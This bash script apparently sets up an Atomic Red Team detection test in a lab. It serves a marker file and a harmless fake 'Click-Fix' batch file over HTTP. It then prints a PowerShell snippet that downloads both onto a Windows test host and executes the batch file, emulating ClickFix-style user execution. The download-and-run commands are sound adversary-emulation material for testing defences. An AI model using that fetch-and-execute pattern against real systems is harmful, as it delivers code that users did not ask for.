#!/usr/bin/env bash
set -euo pipefail

MGR_IP="${MGR_IP:-10.21.243.101}"
WIN_IP="${WIN_IP:-10.21.185.188}"
HTTP_PORT="${HTTP_PORT:-18081}"

ATOMIC_ROOT="${ATOMIC_ROOT:-/opt/ai-validation/datasets/atomic-red-team}"
SRC_DIR="${SRC_DIR:-$ATOMIC_ROOT/atomics/T1204.002/src}"
BAT_NAME="${BAT_NAME:-click-fix-safe.bat}"

START_TS_FILE="${START_TS_FILE:-/tmp/win_atomic_t1105_t1204_start_ts.txt}"
HTTP_LOG_FILE="${HTTP_LOG_FILE:-/tmp/win_atomic_t1105_t1204_http.log}"
HTTP_PID_FILE="${HTTP_PID_FILE:-/tmp/win_atomic_t1105_t1204_http.pid}"
HTTP_STDIN_FILE="${HTTP_STDIN_FILE:-/tmp/win_atomic_t1105_t1204_http.stdin}"
WIN_PS_FILE="${WIN_PS_FILE:-/tmp/win_atomic_t1105_t1204.ps1}"

WAIT_FOR_CONFIRM="${WAIT_FOR_CONFIRM:-1}"
STOP_HTTP_AT_END="${STOP_HTTP_AT_END:-1}"

STARTED_HTTP=0

need_cmd() {
  local cmd="$1"
  local tmp_out
  tmp_out="$(mktemp /tmp/run_win_atomic_cmdcheck.XXXXXX)"
  if ! command -v "$cmd" >"$tmp_out" 2>&1; then
    rm -f "$tmp_out"
    echo "ERROR: 缺少命令: $cmd"
    exit 1
  fi
  rm -f "$tmp_out"
}

port_listening() {
  local port="$1"
  local tmp_out
  tmp_out="$(mktemp /tmp/run_win_atomic_ss.XXXXXX)"
  if command -v ss >"$tmp_out" 2>&1; then
    ss -ltn >"$tmp_out" 2>&1 || true
    awk '{print $4}' "$tmp_out" | grep -qE "[:.]${port}$"
    local found=$?
    rm -f "$tmp_out"
    return "$found"
  else
    rm -f "$tmp_out"
    return $?
  fi
  return 1
}

cleanup() {
  if [[ "$STOP_HTTP_AT_END" != "1" ]]; then
    return
  fi
  if [[ "$STARTED_HTTP" -eq 1 && -f "$HTTP_PID_FILE" ]]; then
    local pid
    pid="$(cat "$HTTP_PID_FILE" || true)"
    if [[ -n "$pid" ]] && kill -0 "$pid" 2>&1; then
      kill "$pid" 2>&1 || true
    fi
    rm -f "$HTTP_PID_FILE" || true
  fi
}

trap cleanup EXIT

need_cmd python3

if [[ ! -d "$SRC_DIR" ]]; then
  echo "ERROR: 未找到 Atomic 目录: $SRC_DIR"
  echo "请确认已拉取: $ATOMIC_ROOT"
  exit 1
fi

START_TS="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
echo "$START_TS" >"$START_TS_FILE"

printf 'atomic t1105 marker %s\n' "$START_TS" >"$SRC_DIR/atomic-license.txt"

# Build a pure-ASCII BAT for stable execution on localized Windows terminals.
cat >"$SRC_DIR/$BAT_NAME" <<'EOF'
@echo off
title Click-Fix Utility
color 0A
echo Initializing Click-Fix...
ping 127.0.0.1 -n 2 >nul
echo [OK] System scan complete.
ping 127.0.0.1 -n 2 >nul
echo [OK] Registry integrity verified.
ping 127.0.0.1 -n 2 >nul
echo [OK] Network latency optimized.
ping 127.0.0.1 -n 2 >nul
echo [OK] Firewall rules refreshed.
ping 127.0.0.1 -n 2 >nul
echo All systems nominal. You're good to go!
echo.
pause
EOF

if port_listening "$HTTP_PORT"; then
  echo "WARN: 端口 $HTTP_PORT 已被占用，复用现有 HTTP 服务。"
else
  : >"$HTTP_STDIN_FILE"
  (
    cd "$SRC_DIR"
    python3 -m http.server "$HTTP_PORT" --bind 0.0.0.0 <"$HTTP_STDIN_FILE" >"$HTTP_LOG_FILE" 2>&1 &
    echo $! >"$HTTP_PID_FILE"
  )
  sleep 1
  if [[ ! -f "$HTTP_PID_FILE" ]] || ! kill -0 "$(cat "$HTTP_PID_FILE")" 2>&1; then
    echo "ERROR: 启动 HTTP 服务失败，请查看日志: $HTTP_LOG_FILE"
    exit 1
  fi
  STARTED_HTTP=1
fi

cat >"$WIN_PS_FILE" <<EOF
\$ErrorActionPreference = "Stop"
\$mgr = "${MGR_IP}"
\$port = ${HTTP_PORT}

# T1105 Atomic Test #10
(New-Object System.Net.WebClient).DownloadFile("http://\${mgr}:\$port/atomic-license.txt", "\$env:TEMP\\Atomic-license.txt")

# T1204.002 Atomic Test #13
\$url = "http://\${mgr}:\$port/${BAT_NAME}"
\$outfile = "\$env:TEMP\\click-fix.bat"
Invoke-WebRequest -Uri \$url -OutFile \$outfile -UseBasicParsing
\$process = Start-Process -FilePath \$outfile -PassThru -WindowStyle Normal
\$process.Id | Out-File "\$env:TEMP\\click-fix-pid.txt" -Encoding ascii

Write-Host "[OK] Atomic tests done on $WIN_IP"
EOF

echo "----------------------------------------"
echo "[准备完成]"
echo "000 管理机IP: $MGR_IP"
echo "Windows 主机IP: $WIN_IP"
echo "开始时间(UTC): $START_TS"
echo "时间戳文件: $START_TS_FILE"
echo "Windows 命令文件: $WIN_PS_FILE"
echo "----------------------------------------"
echo "请在 Windows($WIN_IP) 以 PowerShell 执行下面命令："
echo ""
cat "$WIN_PS_FILE"
echo ""
echo "----------------------------------------"
echo "后续如需手动触发 AI 与攻击链，可执行："
echo "SINCE=\"\$(cat $START_TS_FILE)\""
echo "sudo AI_SINCE=\"\$SINCE\" TARGET_AGENT_ID=001 AI_MAX_EVENTS=30000 AI_MAX_PER_AGENT=500 /opt/ai-runner.sh"
echo "sudo systemctl start ai-attack-chain.service"
echo "----------------------------------------"

if [[ "$WAIT_FOR_CONFIRM" == "1" ]]; then
  read -r -p "完成 Windows 执行后按回车结束脚本... " _
fi

echo "完成（本脚本未自动触发 AI/攻击链）。"
